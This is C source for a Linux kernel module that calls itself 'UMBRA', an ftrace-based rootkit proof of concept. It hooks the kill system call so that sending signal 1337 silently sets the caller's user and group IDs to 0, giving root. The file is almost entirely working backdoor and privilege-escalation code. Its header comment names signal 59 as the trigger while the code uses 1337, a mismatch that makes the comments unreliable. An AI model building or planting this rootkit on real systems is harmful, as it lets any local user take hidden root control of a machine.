/*
 * ==========================================================================
 * Project: UMBRA
 * Target: Linux x86_64 (7.2.15+kali-amd64)
 *
 * Description:
 *   ftrace-based rootkit PoC that hooks __x64_sys_kill. When signal 1337
 *   is delivered, execution is redirected to LPE() instead
 *   of the real kill, escalating the caller's credentials to uid/gid 0.
 *
 * Function name meanings:
 *   hook_kill  - Intercepts the kill syscall. Inspects the signal number
 *                and, if it equals 59, calls LPE() and returns 0
 *                (suppressing the signal). Otherwise falls back to the
 *                original kill via orig_kill.
 *   LPE        - Allocates a new struct cred, sets uid/gid/euid/suid/
 *                fsuid to 0 (root), and commits it to the current task,
 *                granting root privileges.
 *   umbra_init - Module entry point. Registers the ftrace hook on
 *                __x64_sys_kill so the kill syscall is intercepted.
 *   umbra_exit - Module exit point. Removes the ftrace hook and restores
 *                the original kill behavior.
 * ==========================================================================
 */

  #include <linux/init.h>
  #include <linux/module.h>
  #include <linux/kernel.h>
  #include <linux/syscalls.h>
  #include "ftrace_helper.h"

  MODULE_LICENSE("GPL");
  MODULE_AUTHOR("D4LT0N <resd4lt0n@gmail.com>");
  MODULE_DESCRIPTION("UMBRA: ftrace hook on __x64_sys_kill; signal 1337 -> root via LPE");

  static asmlinkage long(*orig_kill)(const struct pt_regs *);

  static void LPE(void);

  /* TODO: intercept kill syscall; signal 1337 triggers LPE, else pass to orig_kill */
  static asmlinkage int hook_kill(const struct pt_regs *regs){

      int signal;
      signal = regs->si;

      if(signal == 1337){
          LPE();
          return 0;
      }

      return orig_kill(regs);
  }

  /* TODO: grant root by zeroing uid/gid/euid/suid/fsuid on current task creds */
  static void LPE(void){
      struct cred *newcredentials;
      newcredentials = prepare_creds();

      if(newcredentials == NULL){
          return;
      }

      newcredentials->uid.val = 0;
      newcredentials->gid.val = 0;
      newcredentials->suid.val = 0;
      newcredentials->fsuid.val = 0;
      newcredentials->euid.val = 0;

      commit_creds(newcredentials);
  }

  static struct ftrace_hook hooks[] = {
      HOOK("__x64_sys_kill", hook_kill, &orig_kill),
  };

  /* TODO: module entry; install the ftrace hook on __x64_sys_kill */
  static int __init umbra_init(void){
      int error;
      error = fh_install_hooks(hooks, ARRAY_SIZE(hooks));
      if(error){
          return error;
      }
      return 0;
  }

  /* TODO: module exit; remove the ftrace hook and restore original kill */
  static void __exit umbra_exit(void){
      fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
  }

  module_init(umbra_init);
  module_exit(umbra_exit);
